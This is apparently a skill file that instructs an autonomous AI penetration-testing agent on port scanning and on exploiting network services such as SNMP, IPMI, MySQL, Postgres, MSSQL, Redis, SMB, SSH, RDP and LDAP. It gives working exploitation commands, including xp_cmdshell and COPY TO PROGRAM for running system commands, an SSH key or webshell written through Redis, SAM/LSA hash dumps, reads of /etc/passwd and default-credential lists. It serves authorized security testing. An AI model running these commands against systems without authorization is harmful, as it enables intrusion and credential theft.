---
phase: "recon→exploit"
name: network-services
description: "Invoke this skill when the reachable surface is not (only) an HTTP API: port and service discovery with the right intensity tier, then service-specific enumeration and authentication bypass for SNMP, IPMI, databases (MySQL/Postgres/MSSQL/Redis/Mongo/Elastic), SMB/NFS/FTP, SSH/RDP/VNC/WinRM, mail and message queues, and the web-server/CVE layer under a web app."
---

# Network services: ports, protocols, and the service layer under the web app

This skill inherits `operator-protocol`: artefacts over verdicts, read-back before claiming, every
result written to the graph in the step that produced it. It adds the non-HTTP playbook, the scan
intensity tiers, and the web-server/CVE layer.

## 1. Scan intensity tiers — escalate only on a reason

Every pass writes structured output to a file in the intent working directory and is parsed by the
matching parser; never read a raw nmap dump into context.

| Tier | Command | Escalate when |
|---|---|---|
| Discovery | `nmap -sn <cidr>` | host liveness unknown; ICMP may be filtered, re-test with `-Pn` |
| Quick TCP | `nmap -sS --min-rate 5000 --top-ports 1000 -oX top1000.xml <host>` | first pass on any host |
| Full TCP | `nmap -sS -p- --min-rate 5000 -oX alltcp.xml <host>` | quick pass found something, or service count looks thin |
| Service detect | `nmap -sV -sC -p <open,comma,list> -oX svc.xml <host>` | always, on the open ports from the pass above |
| UDP | `nmap -sU --top-ports 50 --max-retries 3 -oX udp.xml <host>` | after TCP; follow up 53/161/500/623 regardless |
| Vuln | `nmap --script vuln -p <ports>` or `nuclei` | a version or service name is already in hand |

Rules:

- **All-ports and service detection are two separate passes.** Never run `-p-` with `-sV -sC`; the full
  sweep finds which ports answer, then service detect only those.
- **`-oX` / `-oA` always.** A scan without structured output did not happen: the parser cannot read it
  and the next agent cannot reproduce it.
- UDP `open|filtered` is uncertain — never write it as `open`. Targeted follow-up only on the critical
  UDP ports (53, 161, 500, 623).
- Filtered or closed is recorded as such and left alone.
- No results: host may be down or filtered → `-Pn`, a smaller range, lower rate; after 3 failed passes
  record the host as "unreachable or heavily firewalled" and stop.
- Slow scan: lower `--min-rate`, narrow the range, or masscan the initial sweep and nmap the survivors.
- Record the pass id and open-port table as a fact the moment the XML is parsed; it is the work list for
  the rest of the round.

## 2. nuclei — run it early, let it finish, never conclude from a partial run

- nuclei is a **primary** scan on any HTTP/web surface, not a last tier. Run a safe baseline as soon as
  a web service is known, before hand-testing.
- Scope by `-tags` (the fingerprinted technology plus `cve`), `-severity`, or `-id CVE-…`; narrower
  passes are faster, quieter and easier to reproduce. Use the safe profile of the `nuclei-scan` skill
  (`-duc -ni -nc`, `-rl` explicit, `-jsonl -o` to a relative path, `-etags dos,intrusive,fts,brute-force`).
- Templates match on **response content**. Never pick templates by grepping the library for a product
  name: CVE templates are named `CVE-<year>-<id>.yaml`, so `grep nextjs` misses them. Choose by tag,
  severity, or the template id a CVE lookup gave you.
- A broad scan outlives the default timeout: raise the timeout or run it backgrounded with output to a
  file, and parse in a separate step.
- **Hard rule: a scan that timed out, was killed, or was name-grepped did not run.** Never write "no
  vulnerability" or "clean" from a truncated, killed or partially-covered scan. Re-run it scoped, or
  record the coverage gap as a limit.
- A template firing is a **lead**: reproduce it independently, measure impact, and bind the captured
  traffic before it can be a finding (see `nuclei-scan` and `finding-evidence`).

## 3. Ordering by expected value

Work every service in this order, and stop climbing the moment a rung is proven and recorded:

1. **Unauthenticated access** — no-auth Redis/Mongo/Elastic, cipher-zero IPMI, anon FTP, NFS exports,
   null SMB, trust-auth Postgres, anonymous LDAP bind.
2. **Default credentials** — database `root`/`sa`/`postgres`, `guest:guest` RabbitMQ, SNMP `public`,
   management consoles, VNC with no password.
3. **Known CVEs with a public exploit** — exact version first, then the exploit.
4. **Information disclosure that yields credentials** — SNMP community strings, NFS shares, config
   backups, `.env`, SMB readable shares, LDAP anonymous dump.
5. **Chaining** — a recovered credential against another host or service, a new segment, a web app
   behind the same box.

Within one service: probe → authenticate → reach the data-or-RCE path → capture the proof artefact.
A `200`, a banner or a version match is a step, not the finding.

## 4. Per-protocol playbooks

Each entry is: probe first (unauthenticated), then the auth path, then the RCE-or-data path, then the
artefact that confirms it. A default credential that works is recorded and used; never left in chat.

### SNMP (161/UDP)
- Probe: `snmpwalk -v2c -c public <t>` and `-v1`; `onesixtyone -c communities.txt <t>` with
  `public,private,community,manager,cisco,internal`.
- Data: `snmpwalk -v2c -c <str> <t> 1.3.6.1.2.1` — sysDescr, interfaces, routes, running processes,
  installed software; `snmpwalk … 1.3.6.1.4.1` for vendor branches.
- Write: `snmpset` on a writable community → config change (record as a capability, do not brick).
- Artefact: the community string plus the walked OID output (sysDescr and a process/route table),
  and any credential string found in a config OID.

### IPMI (623/UDP)
- Probe: `nmap --script ipmi-version,ipmi-cipher-zero -sU -p 623 <t>`;
  `ipmitool -I lanplus -H <t> -C 0 -U '' -P '' user list` (cipher-zero no-auth).
- Auth/default: `-U admin -P admin` (and `ADMIN/ADMIN`, empty).
- Data/RCE: `ipmitool … user list`, `channel authcap`, `mc info`; dumped hashes from
  `--script ipmi-dump-hashes` → hashcat `-m 7300` offline only.
- Artefact: the no-auth `user list` with usernames and privilege levels, or the version banner.

### MySQL (3306)
- Probe: `mysql -h <t> -u root --connect-timeout=5 -e 'select version(),user(),@@version_compile_os'`
  with empty password; then `root/root`, `root/password`.
- Auth path: small curated set (section 5), then `mysql -h <t> -u <u> -p` and `SHOW DATABASES`.
- Data/RCE: `SELECT LOAD_FILE('/etc/passwd')`; with `FILE` + writable `plugin_dir` →
  `SELECT @@plugin_dir` then UDF `sys_exec('id')`.
- Artefact: the version/user row, the database list, a file-read result or `id` output.

### PostgreSQL (5432)
- Probe: `psql -h <t> -U postgres -c 'select version()'` with no password (trust auth); try `postgres`.
- Auth path: curated set; then `\l`, `\du`.
- Data/RCE: superuser → `COPY (SELECT '') TO PROGRAM 'id';`; `pg_read_file('/etc/passwd')`;
  foreign data wrappers for file read when not superuser.
- Artefact: `version()` and role list, or the `COPY TO PROGRAM` command output.

### MSSQL (1433)
- Probe: `netexec mssql <t> -u sa -p ''`, then `sa/sa`; `impacket-mssqlclient <t> -windows-auth` only
  with a domain credential; `nmap --script ms-sql-info,ms-sql-empty-password -p 1433 <t>`.
- Data/RCE: `EXEC sp_configure 'show advanced options',1; RECONFIGURE;`
  `EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;` then `EXEC xp_cmdshell 'whoami';` — or `xp_dirtree`
  for hash capture, CLR assembly when xp_cmdshell is blocked.
- Artefact: `whoami` output, or a dumped table, with the login that ran it.

### Redis (6379)
- Probe: `redis-cli -h <t> INFO server`, `KEYS *`, `CONFIG GET dir`, `CONFIG GET dbfilename`.
- Auth: default none; if `NOAUTH` → curated set (`redis`, `password`), then stop.
- Data/RCE: `CONFIG SET dir /root/.ssh` + `dbfilename authorized_keys` + `SET`/`SAVE` key write;
  webshell write to a co-hosted web root; module load / replication when `CONFIG` is denied; Lua
  sandbox escape on old versions.
- Artefact: the `INFO server` version line plus `KEYS *` output (or the read-back of the written key).

### MongoDB (27017)
- Probe: `mongosh --host <t> --eval 'db.adminCommand({listDatabases:1})'`; `mongodump --host <t>`.
- Auth: curl the HTTP status on 27017 (`It looks like you are trying to access MongoDB over HTTP`);
  default no auth; `admin/admin` if auth is on.
- Data: `db.getCollectionNames()` per DB, `db.<c>.find().limit(5)` then the count and every collection
  name and size.
- Artefact: database list, collection list, one verbatim document.

### Elasticsearch (9200/9300)
- Probe: `curl -s <t>:9200` → version; `curl -s <t>:9200/_cat/indices?v`; `/_cluster/health`.
- Data: `_cat/nodes`, `_cat/indices`, `_search?size=1` on the index with the largest doc count;
  scripting or snapshot-repo writes only as a capability note.
- Artefact: the version JSON, index list with doc counts, one document; scripted RCE only if the
  product's own flow proves it.

### SMB (445/139)
- Probe: `netexec smb <t> -u '' -p '' --shares`; `smbclient -L //<t> -N`;
  `enum4linux-ng -A <t>` (null session: users, shares, policy, groups, signing).
- Signing: `netexec smb <t>` → `signing: False` is a relay note, not a finding by itself.
- Auth path: curated domain/local credential, `netexec smb <t> -u <u> -p <p> --shares`.
- Data: `smbclient //<t>/<share> -N` readable shares; `netexec smb <t> … --sam/--lsa/--dpapi` only with
  a local-admin credential; `smb-vuln-ms17-010` script for EternalBlue; ProFTPD-style checks are FTP.
- Artefact: the share listing and a file's bytes; a null-session user list is a lead to spray offline.

### NFS (2049)
- Probe: `showmount -e <t>`; `rpcinfo -p <t>`; mount `mount -t nfs <t>:/export /mnt` (read first only).
- Data: read the export root; look for backups, `.ssh`, configs; a writable export → capability note
  (no-copy write to a stranger's file).
- Artefact: the `showmount -e` list plus one file read from the export.

### FTP (21)
- Probe: `anonymous` / `anonymous@` / empty, `ftp`/`ftp`; `ls -la`, `cd ..`, `SITE HELP`.
- Auth path: curated set; banner/version → CVE mapping (vsftpd 2.3.4 backdoor on 6200, ProFTPD
  `SITE CPFR`/`SITE CPTO`).
- Data/RCE: readable/writable directories; writable + web root → upload and fetch; backdoor or
  mod_copy copy to webroot.
- Artefact: the login transcript, the listing, or the fetched file.

### SSH (22)
- Probe: banner `nc -vn <t> 22` (or `ssh -v`); `ssh -o PreferredAuthentications=none <t>` → accepted
  methods; `ssh-audit <t>` for kex/cipher and version.
- Version → CVE mapping: regreSSHion (CVE-2024-6387, 8.5–9.7 glibc), CVE-2025-26465/26466
  (9.5p1–9.8p1); user enum CVE-2018-15473 (<7.7). Only `publickey` accepted → no password guessing.
- Auth path: harvested keys only (never an online password brute); `~/.ssh` key material from another
  rung.
- Artefact: the banner line, the accepted-method list, and a key that actually logs in.

### RDP (3389)
- Probe: `nmap -p 3389 --script rdp-ntlm-info,rdp-enum-encryption <t>` → NLA/version; BlueKeep
  `rdp-vuln-ms12-020` only on old builds.
- Auth: curated set / harvested credential (`netexec rdp <t> -u <u> -p <p>`).
- Data: log in → session list, mapped drives, clipboard; a launcher shell only from a proven cred.
- Artefact: the NLA/encryption response, and the authenticated session's lock-screen/username proof.

### VNC (5900+)
- Probe: `nmap --script vnc-info -p 5900 <t>`; `vncviewer -passwd` empty / `vnckey`; no-auth is common.
- Auth: weak default password (curated); `vncpasswd` offline on a captured file.
- Data: desktop view → what the user is logged into; screenshot as evidence.
- Artefact: a screenshot or the `vnc-info` security-types response showing `None`.

### WinRM (5985/5986)
- Probe: `curl http://<t>:5985/wsman` (401 = present); `netexec winrm <t> -u <u> -p <p>`.
- Auth: curated set / harvested credential.
- Data/RCE: with a credential, `evil-winrm -i <t> -u <u> -p <p>` → `whoami /all`, `net user`, local
  admin check.
- Artefact: the authenticated `whoami` and privilege line.

### SMTP / POP3 / IMAP (25/465/587/110/143/993/995)
- Probe: `nc <t> 25` → `EHLO x`; `VRFY <user>`, `RCPT TO:<user>`; open relay test `MAIL FROM`+`RCPT TO`
  to an external address; NTLM in `AUTH` (`smtp-ntlm-info` script).
- Auth path: curated set on 110/143/993/995 and 587; default accounts.
- Data: mailbox listing, message read → password-reset tokens and PII.
- Artefact: the relay transcript (relay accepted to an external domain), or a mailbox listing.

### RabbitMQ / AMQP (5672, 15672) and MQTT (1883/8883)
- RabbitMQ: `guest:guest` against the management UI `http://<t>:15672` and AMQP 5672; default vhost
  `%2f`; list queues, bindings, messages; `rabbitmqadmin` with a default credential.
- MQTT: `mosquitto_sub -h <t> -t '#' -C 5` unauthenticated (subscribe = full read); `mosquitto_pub`
  publish one canary message (read back, never a bridge command).
- Artefact: queue/message dump or the MQTT payload stream with the topic tree.

### LDAP (389/636)
- Probe: `ldapsearch -x -H ldap://<t> -b "" -s base namingContexts`; anonymous bind
  `ldapsearch -x -H ldap://<t> -b '<base>' '(objectClass=*)'`; `ldapwhoami -x -H ldap://<t>`.
- Data: users `(sAMAccountName=*)`, groups, password policy; a dumped entry list is the lead for a
  roast or spray (offline only).
- Artefact: the base DN response and the anonymous entry count.

### Docker / Kubernetes exposure (exposure checks only)
- Docker 2375/2376: `curl -s <t>:2375/version` and `/containers/json`; a 200 is an unauthenticated
  control plane — record it, and prove one read (`/containers/<id>/logs`) before claiming write.
- Kubelet 10250: `curl -k https://<t>:10250/pods` (anonymous pod list) and `/metrics`; etcd 2379:
  `etcdctl --endpoints=http://<t>:2379 get / --prefix --keys-only`.
- K8s API 6443: `curl -k https://<t>:6443/api` and `/api/v1/namespaces` unauthenticated.
- Artefact: the version JSON, container/namespace list, or etcd key list. Escape paths are the
  `cloud-attack` skill's job, not this one.

## 5. Credential discipline

- **Unauthenticated first, always.** The real win is the service that answers without a login; try
  that before any credential.
- **Never a mega wordlist online.** A small curated set only: the service's own defaults + harvested
  credentials already in the graph + the engagement's derived pattern + a handful of common
  (`root`, `admin`, `password`, `123456`, `changeme`). Big lists are for offline hash cracking.
- Count and log each attempt; after the small set fails, record the failed vector as a fact and move
  on. Do not escalate to a bigger list at network RTT.
- A credential that works is recorded immediately with source and the service/host it is valid for;
  re-try it against sibling services once, and stop.

## 6. What "exhausted" records, and what a genuine negative looks like

Before any service may be called exhausted, the graph holds one coverage row carrying all of:

1. Host and port, the exact nmap version/service line, and the pass id of the scan that found it.
2. Every probe tried, in order, with the exact command and the server's answer (`NOAUTH`, 401, refusal,
   empty listing).
3. The credential set attempted (the actual values or their ids), and the number of attempts.
4. The proof artefact if one exists, bound to its traffic; if none, the last response that closed it.
5. The conclusion word: `ruled_out` with the reason, or `hypothesis` with the next test named.

A hardened service's negative reads like: "MySQL 8.0.36 on 3306: root/'' and root/root rejected
(ER_ACCESS_DENIED, 5 attempts logged); no `FILE`; `LOAD_FILE` not reached. Hardened — re-open only
with a valid credential from another rung." Not "no issues found".

## 7. The web-server / CVE layer under a web app

- **Version-to-CVE mapping is exact.** Record the full banner/version string (`Apache/2.4.49 (Unix)`,
  `nginx/1.18.0`, `OpenSSH_8.9p1`) and match it to the advisory range. "Outdated" is not a finding;
  "2.4.49 → CVE-2021-41773, check the traversal" is a lead.
- **A fired version check is still a lead**: run the actual request (traversal path, exploit template)
  and read the response before claiming it.
- **Admin panel exposure is not a finding by itself.** `/admin`, `/manager/html`, `/phpmyadmin` exist
  by design; a finding only if default credentials log in, the panel leaks data without auth, or it
  serves a known CVE. Record the panel as an asset and a lead.
- **Directory listing** at a server root is Low at most unless it exposes backups, source, credentials
  or PII — then re-rate from what the listing actually reveals.
- **Non-findings**: missing security headers (CSP, X-Frame-Options, HSTS) and self-signed/expired
  certificates are not reportable. Note them in the asset record, never as a finding.
- Web-server paths worth one fuzz pass (`ffuf -w paths.txt -mc 200,301,302,401,403`): `.git/HEAD`,
  `.env`, `web.config`, `*.bak`/`*.old`, `server-status`, `nginx_status`, `stub_status`, `.htaccess`,
  `/icons/`. Use the fuzzer, not a curl loop.
- Server CVEs to test by version: Apache 2.4.49/2.4.50 (CVE-2021-41773/42013), nginx alias traversal
  and CVE-2017-7529, IIS short-name/WebDAV/CVE-2021-31166, Tomcat manager defaults.

## Completion self-check

- [ ] Scan passes are separate (quick / full TCP / service / UDP), each with `-oX`/`-oA`, and the open
      port table is recorded as a fact with its pass id.
- [ ] nuclei was run early on every HTTP surface, scoped by tag/severity/id, allowed to finish, and
      every hit is either reproduced and bound or recorded as a dropped false positive.
- [ ] No conclusion ("clean", "no vuln") rests on a timed-out, killed or name-grepped scan.
- [ ] Per service, the unauthenticated probe came first; then defaults; then the public-exploit CVE;
      then the credential-leaking disclosure; then chaining — in that order.
- [ ] No online credential attempt exceeded the curated set; every attempt is logged and the
      credential set is in the coverage row.
- [ ] Every service has a coverage row naming commands, answers, attempts, and a verdict; a hardened
      negative reads as evidence, not as a slogan.
- [ ] The web-server layer used exact versions, and no missing-header, self-signed-cert, admin-panel-
      presence or bare directory-listing record was written as a finding.
- [ ] Every proven rung is bound to captured traffic and recorded with `report_finding` / `record_fact`
      in the step it was obtained.
